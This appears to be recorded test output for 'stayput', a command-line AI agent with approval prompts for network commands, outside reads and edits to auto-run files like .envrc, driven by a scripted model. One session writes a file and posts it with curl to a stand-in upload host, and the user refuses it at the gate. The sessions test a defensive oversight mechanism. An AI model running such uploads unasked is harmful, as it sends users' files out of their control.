## 01-help

```text
$ stayput --help
Stayput works in the current folder and asks before anything leaves it.
Use:
stayput "summarize notes.md": do one task
stayput: asks for tasks one by one
stayput -: reads the task from standard input
Commands:
stayput start "task": do a task in the background
stayput mcp: MCP servers that a task can use
stayput guest name ["task"]: claude, codex, pi, opencode or gemini, isolated
stayput terminal: a shell that goes on when its window is closed
stayput sessions: list sessions
stayput attach [name]: show a session; without a name the waiting one
stayput say name "message": send a message to a session
stayput end name: stop a session
stayput app: open the app in the browser
stayput pair name: connect a phone or another computer
stayput devices: list connected devices
stayput approve [number]: decide about a task that waits for approval
stayput undo: take back the newest change
stayput tasks: list tasks
stayput prompts: list prompts and skills. Start one with stayput "/NAME text"
stayput stop: stop all running tasks
stayput models: list models and saved keys
stayput doctor: check model, isolation, keys and journal
stayput journal verify: check the record of what happened
stayput search "text": find lines in the history of all sessions
stayput export name: the conversation as Markdown
stayput branch name: copy a conversation into a new session
stayput help command: help about one command
Options:
--model name: local, anthropic or anthropic:id
--port number: the port of a model engine on this computer
--json: one JSON object per line
-q, --quiet: only approvals, errors and the result
-v, --verbose: also finished steps, the folder and error details
--plain: no bell
--mcp name: use an MCP server for the task, may be given more than once
-h, --help: this help
-V, --version: the version

[exit 0, 0.86 s]

$ stayput -h
Stayput works in the current folder and asks before anything leaves it.
Use:
stayput "summarize notes.md": do one task
stayput: asks for tasks one by one
stayput -: reads the task from standard input
Commands:
stayput start "task": do a task in the background
stayput mcp: MCP servers that a task can use
stayput guest name ["task"]: claude, codex, pi, opencode or gemini, isolated
stayput terminal: a shell that goes on when its window is closed
stayput sessions: list sessions
stayput attach [name]: show a session; without a name the waiting one
stayput say name "message": send a message to a session
stayput end name: stop a session
stayput app: open the app in the browser
stayput pair name: connect a phone or another computer
stayput devices: list connected devices
stayput approve [number]: decide about a task that waits for approval
stayput undo: take back the newest change
stayput tasks: list tasks
stayput prompts: list prompts and skills. Start one with stayput "/NAME text"
stayput stop: stop all running tasks
stayput models: list models and saved keys
stayput doctor: check model, isolation, keys and journal
stayput journal verify: check the record of what happened
stayput search "text": find lines in the history of all sessions
stayput export name: the conversation as Markdown
stayput branch name: copy a conversation into a new session
stayput help command: help about one command
Options:
--model name: local, anthropic or anthropic:id
--port number: the port of a model engine on this computer
--json: one JSON object per line
-q, --quiet: only approvals, errors and the result
-v, --verbose: also finished steps, the folder and error details
--plain: no bell
--mcp name: use an MCP server for the task, may be given more than once
-h, --help: this help
-V, --version: the version

[exit 0, 0.12 s]

$ stayput models --help
stayput models: list models and saved keys
--exam: test the model and give it a grade
--key anthropic: save the key, which is asked for and not shown
--forget anthropic: remove the saved key
Options:
--model name: local, anthropic or anthropic:id
--port number: the port of a model engine on this computer
--json: one JSON object per line
-q, --quiet: only approvals, errors and the result
-v, --verbose: also finished steps, the folder and error details
--plain: no bell
--mcp name: use an MCP server for the task, may be given more than once
-h, --help: this help
-V, --version: the version

[exit 0, 0.12 s]

$ stayput undo --help
stayput undo: take back the newest change
--force: also files that changed since; they are saved first
Options:
--model name: local, anthropic or anthropic:id
--port number: the port of a model engine on this computer
--json: one JSON object per line
-q, --quiet: only approvals, errors and the result
-v, --verbose: also finished steps, the folder and error details
--plain: no bell
--mcp name: use an MCP server for the task, may be given more than once
-h, --help: this help
-V, --version: the version

[exit 0, 0.26 s]

$ stayput approve --help
stayput approve [number]: decide about a task that waits for approval
Options:
--model name: local, anthropic or anthropic:id
--port number: the port of a model engine on this computer
--json: one JSON object per line
-q, --quiet: only approvals, errors and the result
-v, --verbose: also finished steps, the folder and error details
--plain: no bell
--mcp name: use an MCP server for the task, may be given more than once
-h, --help: this help
-V, --version: the version

[exit 0, 0.3 s]

$ stayput --version
stayput 0.1.0

[exit 0, 0.13 s]
```

## 02-usage-errors

```text
$ stayput --bogus
Error: Unknown argument: --bogus
For help, run: stayput --help

[exit 64, 0.9 s]

$ stayput --model gpt x
Error: --model takes local, anthropic or anthropic:id
For help, run: stayput --help

[exit 64, 0.14 s]

$ stayput -q -v x
Error: These cannot be used together: --quiet and --verbose
For help, run: stayput --help

[exit 64, 0.19 s]

$ stayput x tasks
Error: Give a task or a command, not both.

[exit 64, 0.21 s]

$ stayput ''
Error: The task is empty.

[exit 64, 0.36 s]

$ stayput --key invented-123
The key is never given on the command line. Use: stayput models --key anthropic

[exit 64, 0.18 s]

$ stayput --port high x
Error: --port does not accept: high
For help, run: stayput --help

[exit 64, 0.12 s]

$ stayput undoo
Error: undoo is not a command. Did you mean: stayput undo
To send the word to the model as a task, run: stayput -- undoo

[exit 64, 0.09 s]
```

## 03-first-start-no-model

```text
$ stayput 'do it'
Error: No model is running on this computer. Start llama-server and try again.

[exit 1, 1.66 s]

$ stayput
Type a task and press Enter. An empty line ends. Each task starts fresh.
>>> keys 'hello\n' at 0.1 s
hello
Error: No model is running on this computer. Start llama-server and try again.
Type a task and press Enter. An empty line ends. Each task starts fresh.
>>> keys '\n' at 0.5 s


[exit 1, 0.46 s]

$ stayput doctor
Model: No model is running on this computer. Start llama-server and try again.
Sandbox: works. Commands run isolated.
Keys: the key store of the system cannot be used: it did not answer as expected
The journal is whole.

[exit 1, 1.09 s]

$ stayput models
No model is running on this computer. Start llama-server and try again.
the key store of the system cannot be used: it did not answer as expected

[exit 0, 0.14 s]
```

## 04-port-closed

```text
$ stayput --port 1 'do it'
Error: the model is not reachable

[exit 1, 1.7 s]

$ stayput --model anthropic 'do it'
Error: the key store of the system cannot be used: it did not answer as expected

[exit 1, 0.52 s]

$ stayput --model anthropic --port 1 'do it'
Error: The option --port is only for a model on this computer.

[exit 1, 0.42 s]
```

## 05-normal-task

```text
$ stayput 'do it'
Model: scripted
Read notes.md
answer: It is a meeting.
answer: The budget is 40 euro.
Done.

[exit 0, 2.22 s]
```

## 06-long-answer

```text
$ stayput 'do it'

~~ 2.1 s with no output ~~
Model: scripted
answer: The meeting was about the budget. The budget is 40 euro, e.g. for food.
answer: Three points follow:
answer: 1. Book the room.
answer: 2. Send the invitation.
answer: 3. Bring 2.5 kg of coffee.
answer: ` ` `
answer: cp notes.md notes.bak
answer: ` ` `

~~ 3.7 s with no output ~~
answer: This part has no full stop and keeps going on and on This part has no
answer: full stop and keeps going on and on This part has no full stop and keeps
answer: going on and on This part has no full stop and keeps going on and on
answer: This part has no full stop and keeps going on and on This part has no
answer: full stop and keeps going on and on This part has no full stop and keeps
answer: going on and on This part has no full stop and keeps going on and on
answer: This part has no full stop and keeps going on and on This part has no
answer: full stop and keeps going on and on This part has no full stop and keeps
answer: going on and on This part has no full stop and keeps going on and on
answer: This part has no full stop and keeps going on and on This part has no
answer: full stop and keeps going on and on This part has no full stop and keeps
answer: going on and on This part has no full stop and keeps going on and on
answer: This part has no full stop and keeps going on and on This part has no
answer: full stop and keeps going on and on This part has no full stop and keeps
answer: going
answer: on and on This part has no full stop and keeps going on and on This part
answer: has no full stop and keeps going on and on This part has no full stop
answer: and keeps going on and on This part has no full stop and keeps going on
answer: and on This part has no full stop and keeps going on and on This part
answer: has no full stop and keeps going on and on
answer: That is all.
Done.

[exit 0, 6.47 s]
```

## 07-bare-prompt

```text
$ stayput
Type a task and press Enter. An empty line ends. Each task starts fresh.
>>> keys 'sumarize\x7f\x7f\x7f\x7fmarize notes.md\n' at 0.8 s
sumarize<08> <08><08> <08><08> <08><08> <08>marize notes.md
Model: scripted
answer: First.
Done.
Type a task and press Enter. An empty line ends. Each task starts fresh.
>>> keys 'again\n' at 2.2 s
again
Model: scripted
answer: Second.
Done.
Type a task and press Enter. An empty line ends. Each task starts fresh.
>>> keys '\n' at 2.8 s


[exit 0, 2.85 s]
```

## 08-slow-model

```text
$ stayput 'do it'
Model: scripted

~~ 30.0 s with no output ~~
Still working.

~~ 30.1 s with no output ~~
Still working.

~~ 4.9 s with no output ~~
answer: Here at last.
Done.

[exit 0, 67.03 s]
```

## 09-slow-stream

```text
$ stayput 'do it'
Model: scripted

~~ 30.1 s with no output ~~
Still working.

~~ 10.0 s with no output ~~
answer: The answer starts and then pauses for a while and ends here.
Done.

[exit 0, 41.94 s]
```

## 10-approve-edit

```text
$ stayput 'do it'
Model: scripted
<07>Approval needed.
Stayput wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with stayput undo
Type yes, no, or more. Then press Enter.
>>> keys 'yes\n' at 2.4 s
yes
Approved.
Edit .envrc, lines added: 1, removed: 1
answer: Done.
Note: 1 changed file runs code when you build, install or open the project. Read it first: .envrc
Done.

[exit 0, 2.71 s]
```

## 11-approve-edit-multiline

```text
$ stayput 'do it'
Model: scripted
<07>Approval needed.
Stayput wants to edit a file.
File: WORK/.envrc
Change: lines added: 6, removed: 1
Removes: export PORT=80
Adds, line 1 of 6: export PORT=443
Adds, line 2 of 6: export HOST=a.invalid
Adds, line 3 of 6: empty line
Adds, line 4 of 6: if true; then
Adds, line 5 of 6: [8 spaces] echo ready
Adds, line 6 of 6: fi
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with stayput undo
Type yes, no, or more. Then press Enter.
>>> keys 'more\n' at 2.4 s
more
File: WORK/.envrc
Removes: export PORT=80
Adds, line 1 of 6: export PORT=443
Adds, line 2 of 6: export HOST=a.invalid
Adds, line 3 of 6: empty line
Adds, line 4 of 6: if true; then
Adds, line 5 of 6: [8 spaces] echo ready
Adds, line 6 of 6: fi
Type yes, no, or more. Then press Enter.
>>> keys 'yes\n' at 2.7 s
yes
Approved.
Edit .envrc, lines added: 6, removed: 1
answer: Done.
Note: 1 changed file runs code when you build, install or open the project. Read it first: .envrc
Done.

[exit 0, 3.12 s]
```

## 12-approve-command

```text
$ stayput 'do it'
Model: scripted
<07>Approval needed.
Stayput wants to run a command.
Command: curl -s https://example.invalid/status
Folder: WORK
To: example.invalid, port 443
Data sent: anything the command can read in this folder
Why you are asked: it needs the network
Outside content was read in this task: no
Can be undone: no
Type run, no, or more. Then press Enter.
>>> keys 'run\n' at 1.4 s
run
Approved.
Run curl -s https://example.invalid/status
Failed: Run curl -s https://example.invalid/status
answer: Done.
Done.

[exit 0, 2.78 s]
```

## 13-approve-long-command

```text
$ stayput 'do it'
Model: scripted
<07>Approval needed.
Stayput wants to run a command.
Command: printf %s item-000 item-001 item-002 item-003 item-004 item-005 item-006 item-007 item-008 item-009 item-010 item-011 item-012 item-013 item-014 item-015 item-0 [... 375 characters not shown ...] m-058 item-059 > list.txt && curl -s -d @list.txt https://example.invalid/upload
Folder: WORK
To: example.invalid, port 443
Data sent: anything the command can read in this folder
Why you are asked: it needs the network
Outside content was read in this task: no
Can be undone: no
Only a part is shown. The word more prints all of it. It cannot be approved before that.
Type no or more. Then press Enter.
>>> keys 'run\n' at 1.3 s
run
Not confirmed. Type more first.
Type no or more. Then press Enter.
>>> keys 'more\n' at 1.6 s
more
Command, line 1 of 2: printf %s item-000 item-001 item-002 item-003 item-004 item-005 item-006 item-007 item-008 item-009 item-010 item-011 item-012 item-013 item-014 item-015 item-016 item-017 item-018 item-019 item-020 item-021 item-022 item-023 item-024 item-025 item-026 item-027 item-028 item-029 item-030 item-031 item-032 item-033 item-034 item-035 item-036 item-037 item-038 item-039 item-040 item-041 item-042 item-043 item-044 item-045 item-046 item-047 item-048 item-049 item-050 item-051 item-052 item-053 item
Command, line 2 of 2: -054 item-055 item-056 item-057 item-058 item-059 > list.txt && curl -s -d @list.txt https://example.invalid/upload
Folder: WORK
To: example.invalid, port 443
Type run, no, or more. Then press Enter.
>>> keys 'no\n' at 1.9 s
no
Refused.
answer: Done.
Finished.

[exit 3, 2.14 s]
```

## 14-approve-outside-read

```text
$ stayput 'do it'
Model: scripted
<07>Approval needed.
Stayput wants to read a file outside the folder.
File: TOP/other.txt
Data sent: nothing
Why you are asked: the file is outside the folder
Outside content was read in this task: no
Can be undone: yes
Type yes, no, or more. Then press Enter.
>>> keys 'yes\n' at 2.4 s
yes
Approved.
Read TOP/other.txt
answer: Done.
Done.

[exit 0, 2.68 s]
```

## 15-mistyped

```text
$ stayput 'do it'
Model: scripted
<07>Approval needed.
Stayput wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with stayput undo
Type yes, no, or more. Then press Enter.
>>> keys '\n' at 2.4 s

Not confirmed.
Type yes, no, or more. Then press Enter.
>>> keys 'yse\n' at 2.7 s
yse
Not confirmed.
Type yes, no, or more. Then press Enter.
>>> keys 'y\n' at 3.0 s
y
Not confirmed.
Type yes, no, or more. Then press Enter.
>>> keys 'yes.\n' at 3.4 s
yes.
Not confirmed.
Type yes, no, or more. Then press Enter.
>>> keys '"yes"\n' at 3.7 s
"yes"
Not confirmed.
Type yes, no, or more. Then press Enter.
>>> keys '  YES  \n' at 4.0 s
  YES  
Approved.
Edit .envrc, lines added: 1, removed: 1
answer: Done.
Note: 1 changed file runs code when you build, install or open the project. Read it first: .envrc
Done.

[exit 0, 4.51 s]
```

## 18-half-a-word

```text
$ stayput 'do it'
Model: scripted
<07>Approval needed.
Stayput wants to run a command.
Command: curl -s https://example.invalid/status
Folder: WORK
To: example.invalid, port 443
Data sent: anything the command can read in this folder
Why you are asked: it needs the network
Outside content was read in this task: no
Can be undone: no
Type run, no, or more. Then press Enter.
>>> keys 'mor\n' at 1.2 s
mor
Not confirmed.
Type run, no, or more. Then press Enter.
>>> keys 'no\n' at 1.6 s
no
Refused.
answer: Done.
Finished.

[exit 3, 1.76 s]
```

## 19-refuse

```text
$ stayput 'do it'
Model: scripted
<07>Approval needed.
Stayput wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with stayput undo
Type yes, no, or more. Then press Enter.
>>> keys 'no\n' at 2.4 s
no
Refused.
answer: I did not change anything.
Finished.

[exit 3, 2.61 s]
```

## 20-ctrl-d-at-approval

```text
$ stayput 'do it'
Model: scripted
<07>Approval needed.
Stayput wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with stayput undo
Type yes, no, or more. Then press Enter.
>>> keys '\x04' at 2.4 s
^D<08><08>No answer. Refused.
answer: Done.
Finished.

[exit 3, 2.69 s]
```

## 21-ctrl-c-approval

```text
$ stayput 'do it'
Model: scripted
<07>Approval needed.
Stayput wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with stayput undo
Type yes, no, or more. Then press Enter.
>>> keys '\x03' at 2.2 s
^CNo answer. Refused.
Stopped.

[exit 130, 2.62 s]
```

## 22-ctrl-c-bare-prompt

```text
$ stayput
Type a task and press Enter. An empty line ends. Each task starts fresh.
>>> keys '\x03' at 1.2 s
^C
[exit 130, 1.22 s]
```

## 23-ctrl-c-model-wait

```text
$ stayput 'do it'
Model: scripted
>>> keys '\x03' at 2.0 s
^CStopped.

[exit 130, 2.32 s]
```

## 24-ctrl-c-streaming

```text
$ stayput 'do it'
Model: scripted

~~ 2.1 s with no output ~~
answer: One sentence.
>>> keys '\x03' at 4.6 s
^CStopped.

[exit 130, 4.99 s]
```

## 25-ctrl-c-command

```text
$ stayput 'do it'
Model: scripted
Run sleep 20
>>> keys '\x03' at 3.0 s
^CStopped.

[exit 130, 3.31 s]
```

## 26-pipe-and-approve-later

```text
$ stayput 'do it'  (no terminal)
[stderr] Model: scripted
[stderr] Approval needed.
Stayput wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with stayput undo
Nobody can answer here, so nothing was done.
To decide, run this in a terminal: stayput approve 1a2d7078d30-11b4b-0
The number can be left out: stayput approve

[exit 2, 1.73 s]

$ stayput tasks
do it: waiting for approval. Started 2027-01-02 15:32 UTC. Task 1a2d7078d30-11b4b-0

[exit 0, 0.41 s]

$ stayput approve  (no terminal)
[stderr] Approving needs a terminal. Run this in a terminal: stayput approve

[exit 2, 0.16 s]

$ stayput approve 99999
Error: there is no such task

[exit 1, 0.27 s]

$ stayput approve
Model: scripted
<07>Approval needed.
Stayput wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with stayput undo
Type yes, no, or more. Then press Enter.
>>> keys 'no\n' at 0.4 s
no
Refused.
answer: Done.
Finished.

[exit 3, 0.51 s]

$ stayput approve
Error: No task is waiting for approval.

[exit 1, 0.25 s]
```

## 27-undo

```text
$ stayput undo
Error: there is nothing to undo

[exit 1, 0.39 s]

$ stayput 'do it'
Model: scripted
<07>Approval needed.
Stayput wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with stayput undo
Type yes, no, or more. Then press Enter.
>>> keys 'yes\n' at 0.9 s
yes
Approved.
Edit .envrc, lines added: 1, removed: 1
answer: Changed.
Note: 1 changed file runs code when you build, install or open the project. Read it first: .envrc
Done.

[exit 0, 1.14 s]

$ stayput undo
Restored: .envrc

[exit 0, 0.18 s]

$ stayput undo
Error: there is nothing to undo

[exit 1, 0.27 s]
```

## 28-undo-changed-since

```text
$ stayput 'do it'
Model: scripted
Edit notes.md, lines added: 1, removed: 1
answer: Changed.
Done.

[exit 0, 1.24 s]

$ echo more >> notes.md

$ stayput undo
Error: these files changed since, nothing was undone: notes.md
To save these files and restore them anyway, run: stayput undo --force

[exit 1, 0.19 s]

$ stayput undo --force
Restored: notes.md. A copy is kept in TOP/home/.stayput/saved/4

[exit 0, 0.21 s]
```

## 29-tasks-stop-journal

```text
$ stayput tasks
There are no tasks.

[exit 0, 0.3 s]

$ stayput journal verify
The journal is empty.

[exit 0, 0.32 s]

$ stayput 'summarize notes.md'
Model: scripted
answer: Short.
Done.

[exit 0, 0.69 s]

$ stayput 'read the other file and tell me everything about it, please, in as much detail as you can manage today'  (no terminal)
[stderr] Model: scripted
[stderr] Approval needed.
[stderr] Stayput wants to read a file outside the folder.
[stderr] File: TOP/other.txt
[stderr] Data sent: nothing
[stderr] Why you are asked: the file is outside the folder
[stderr] Outside content was read in this task: no
[stderr] Can be undone: yes
[stderr] Nobody can answer here, so nothing was done.
[stderr] To decide, run this in a terminal: stayput approve 1a2d7079907-11c64-0
[stderr] The number can be left out: stayput approve

[exit 2, 0.52 s]

$ stayput tasks
read the other file and tell me everything about it, please, in as much detail as you can manage tod...: waiting for approval. Started 2027-01-02 15:32 UTC. Task 1a2d7079907-11c64-0
summarize notes.md: done. Started 2027-01-02 15:32 UTC. Task 1a2d70796fa-11c33-0

[exit 0, 0.38 s]

$ stayput stop
Stopped tasks: 0

[exit 0, 0.32 s]

$ stayput journal verify
The journal is whole. Its check value: 741340dd1410b687aaade19a93513d5426c8f51eb96c5d645824979b427630de

[exit 0, 0.25 s]

$ stayput journal verify --head 00
Error: the end of the journal is missing

[exit 1, 0.23 s]
```

## 30-doctor-models

```text
$ stayput doctor
Model on this computer: scripted (llama-server)
Sandbox: works. Commands run isolated.
Keys: the key store of the system cannot be used: it did not answer as expected. Only needed for a cloud model.
Journal: none yet

[exit 0, 0.56 s]

$ stayput models
Model on this computer: scripted (llama-server)
Context size in tokens: 8192
Exam: not taken yet. The model works with grade B.
the key store of the system cannot be used: it did not answer as expected

[exit 0, 0.16 s]

$ stayput models --key openai
Error: Only the provider anthropic is supported.

[exit 1, 0.05 s]

$ stayput models --forget openai
Error: Only the provider anthropic is supported.

[exit 1, 0.06 s]

$ stayput models --key anthropic  (no terminal)
[stderr] Error: Saving a key needs a terminal. Nothing was saved.

[exit 64, 0.08 s]
```

## 31-exam

```text
$ stayput models --exam
Exam: test 1 of 24 finished.
Exam: test 2 of 24 finished.
Exam: test 3 of 24 finished.
Exam: test 4 of 24 finished.
Exam: test 5 of 24 finished.
Exam: test 6 of 24 finished.
Exam: test 7 of 24 finished.
Exam: test 8 of 24 finished.
Exam: test 9 of 24 finished.
Exam: test 10 of 24 finished.
Exam: test 11 of 24 finished.
Exam: test 12 of 24 finished.
Exam: test 13 of 24 finished.
Exam: test 14 of 24 finished.
Exam: test 15 of 24 finished.
Exam: test 16 of 24 finished.
Exam: test 17 of 24 finished.
Exam: test 18 of 24 finished.
Exam: test 19 of 24 finished.
Exam: test 20 of 24 finished.
Exam: test 21 of 24 finished.
Exam: test 22 of 24 finished.
Exam: test 23 of 24 finished.
Exam: test 24 of 24 finished.
Exam grade C. Passed 0 of 24.

[exit 0, 0.37 s]

$ stayput models
Model on this computer: scripted (llama-server)
Context size in tokens: 8192
Exam grade C. Passed 0 of 24.
the key store of the system cannot be used: it did not answer as expected

[exit 0, 0.16 s]
```

## 32-limit-steps

```text
$ stayput 'do it'
Model: scripted
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Note: 80 percent of a limit is used: the number of steps.
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Search this folder
Error: the task reached its limit: the number of steps

[exit 1, 2.65 s]
```

## 33-repeating

```text
$ stayput 'do it'
Model: scripted
Read notes.md
Read notes.md
Error: the model keeps asking for the same thing

[exit 1, 0.85 s]
```

## 34-loading

```text
$ stayput 'do it'
Model: scripted
Error: the model is still loading. Try again soon.

[exit 1, 0.77 s]
```

## 35-busy-1s

```text
$ stayput 'do it'
Model: scripted
Error: too many requests. Try again in 1 second.

[exit 1, 0.78 s]
```

## 36-busy-3s

```text
$ stayput 'do it'
Model: scripted
Error: too many requests. Try again in 3 seconds.

[exit 1, 0.8 s]
```

## 37-busy-25s

```text
$ stayput 'do it'
Model: scripted
Error: too many requests. Try again in 25 seconds.

[exit 1, 0.97 s]
```

## 38-busy

```text
$ stayput 'do it'
Model: scripted
Error: too many requests. Try again later.

[exit 1, 1.34 s]
```

## 39-unauthorized

```text
$ stayput 'do it'
Model: scripted
Error: the key is missing or was not accepted. Save it with: stayput models --key anthropic

[exit 1, 1.33 s]
```

## 40-server-error

```text
$ stayput 'do it'
Model: scripted
Error: the model engine answered with status 500

[exit 1, 1.32 s]
```

## 41-garbage

```text
$ stayput 'do it'
Model: scripted
Error: the answer of the model engine could not be read

[exit 1, 1.38 s]
```

## 42-cut-off

```text
$ stayput 'do it'
Model: scripted
answer: Half a sent
Error: the answer was cut off

[exit 1, 1.48 s]
```

## 43-too-long

```text
$ stayput 'do it'
Model: scripted
Error: the conversation is too long for this model

[exit 1, 1.46 s]
```

## 44-answer-too-long

```text
$ stayput 'do it'
Model: scripted
answer: Half
Error: the answer is longer than the limit

[exit 1, 1.32 s]
```

## 45-no-answer

```text
$ stayput 'do it'
Model: scripted
The model gave no answer.
Done.

[exit 0, 1.35 s]
```

## 46-denied-and-failed

```text
$ stayput 'do it'
Model: scripted
Denied: Read .env. Reason: the file may contain secrets.
Denied: Edit file TOP/other.txt. Reason: files outside the folder cannot be changed.
Denied: Use unknown tool delete. Reason: there is no such tool.
Search this folder
Run exit 3
Failed: Run exit 3
answer: That is all.
Done.

[exit 0, 2.61 s]
```

## 47-run-reverted-and-not-undoable

```text
$ stayput 'do it'
Model: scripted
Run echo 'echo hi' >> .envrc; echo hi > made.txt
Note: Stayput took back changes to files that other programs run by themselves: .envrc. The changed versions are kept in TOP/home/.stayput/quarantine/4.
answer: Ran.
Done.

[exit 0, 2.23 s]
```

## 48-json

```text
$ stayput --json 'do it'
{"v":1,"seq":1,"task":"1a2d7079da5-11c9a-0","type":"started","workspace":"WORK","model":"scripted"}
{"v":1,"seq":2,"task":"1a2d7079da5-11c9a-0","type":"tool_started","effect":{"effect":"read","target":{"root":"workspace","path":"WORK/notes.md","shown":"notes.md","links":1}}}
{"v":1,"seq":3,"task":"1a2d7079da5-11c9a-0","type":"tool_finished","effect":{"effect":"read","target":{"root":"workspace","path":"WORK/notes.md","shown":"notes.md","links":1}},"ok":true}
{"v":1,"seq":4,"task":"1a2d7079da5-11c9a-0","type":"text","text":"Short answer."}
{"v":1,"seq":5,"task":"1a2d7079da5-11c9a-0","type":"finished","exit":"done"}

[exit 0, 0.93 s]
```

## 49-json-approval

```text
$ stayput --json 'do it'
{"v":1,"seq":1,"task":"1a2d7079db0-11c9e-0","type":"started","workspace":"WORK","model":"scripted"}
{"v":1,"seq":2,"task":"1a2d7079db0-11c9e-0","type":"approval_needed","request":{"effect":{"effect":"edit","target":{"root":"workspace","path":"WORK/.envrc","shown":".envrc","links":1},"before":[153,2,253,224,227,4,55,99,86,217,98,38,255,7,159,71,222,244,170,15,18,86,73,131,11,233,128,76,71,132,137,196],"after":[40,180,176,99,119,225,103,169,50,158,248,144,74,5,246,163,183,138,229,134,162,25,47,199,97,145,172,51,134,70,4,16],"added":1,"removed":1},"reason":"starts_by_itself","reversible":true,"tainted":false}}
<07>Approval needed.
Stayput wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with stayput undo
Type yes, no, or more. Then press Enter.
>>> keys 'yes\n' at 1.1 s
yes
Approved.
{"v":1,"seq":3,"task":"1a2d7079db0-11c9e-0","type":"tool_started","effect":{"effect":"edit","target":{"root":"workspace","path":"WORK/.envrc","shown":".envrc","links":1},"before":[153,2,253,224,227,4,55,99,86,217,98,38,255,7,159,71,222,244,170,15,18,86,73,131,11,233,128,76,71,132,137,196],"after":[40,180,176,99,119,225,103,169,50,158,248,144,74,5,246,163,183,138,229,134,162,25,47,199,97,145,172,51,134,70,4,16],"added":1,"removed":1}}
{"v":1,"seq":4,"task":"1a2d7079db0-11c9e-0","type":"tool_finished","effect":{"effect":"edit","target":{"root":"workspace","path":"WORK/.envrc","shown":".envrc","links":1},"before":[153,2,253,224,227,4,55,99,86,217,98,38,255,7,159,71,222,244,170,15,18,86,73,131,11,233,128,76,71,132,137,196],"after":[40,180,176,99,119,225,103,169,50,158,248,144,74,5,246,163,183,138,229,134,162,25,47,199,97,145,172,51,134,70,4,16],"added":1,"removed":1},"ok":true}
{"v":1,"seq":5,"task":"1a2d7079db0-11c9e-0","type":"text","text":"Done."}
{"v":1,"seq":6,"task":"1a2d7079db0-11c9e-0","type":"notice","text":"this task changed 1 files that run code when you build, install or open the project: .envrc","notice":{"code":"runs_later","files":[".envrc"],"total":1}}
{"v":1,"seq":7,"task":"1a2d7079db0-11c9e-0","type":"finished","exit":"done"}

[exit 0, 1.23 s]
```

## 50-quiet

```text
$ stayput --quiet 'do it'
<07>Approval needed.
Stayput wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with stayput undo
Type yes, no, or more. Then press Enter.
>>> keys 'yes\n' at 1.4 s
yes
Approved.
answer: Changed the port.
Note: 1 changed file runs code when you build, install or open the project. Read it first: .envrc

[exit 0, 1.81 s]
```

## 51-quiet-slow

```text
$ stayput -q 'do it'

~~ 34.1 s with no output ~~
answer: Here.

[exit 0, 34.12 s]
```

## 52-verbose

```text
$ stayput --verbose 'do it'
Folder: WORK
Model: scripted
<07>Approval needed.
Stayput wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with stayput undo
Type yes, no, or more. Then press Enter.
>>> keys 'yes\n' at 1.3 s
yes
Approved.
Edit .envrc, lines added: 1, removed: 1
Finished: Edit .envrc, lines added: 1, removed: 1
answer: Done.
Note: 1 changed file runs code when you build, install or open the project. Read it first: .envrc
Done.

[exit 0, 1.74 s]
```

## 53-plain

```text
$ stayput --plain 'do it'
Model: scripted
Approval needed.
Stayput wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with stayput undo
Type yes, no, or more. Then press Enter.
>>> keys 'yes\n' at 1.3 s
yes
Approved.
Edit .envrc, lines added: 1, removed: 1
answer: Done.
Note: 1 changed file runs code when you build, install or open the project. Read it first: .envrc
Done.

[exit 0, 1.78 s]
```

## 54-tee

```text
$ stayput 'do it' | tee out.txt
Model: scripted
Read notes.md
answer: The meeting was about the budget.
answer: The budget is 40 euro, e.g. for food. Three points follow:
answer: 1. Book the room.
answer: 2. Send the invitation.
answer: 3. Bring 2.5 kg of coffee.
answer: ` ` `
answer: cp notes.md notes.bak
answer: ` ` `
answer: This par
Done.

[exit 0, 1.58 s]

[file out.txt]
answer: The meeting was about the budget.
answer: The budget is 40 euro, e.g. for food. Three points follow:
answer: 1. Book the room.
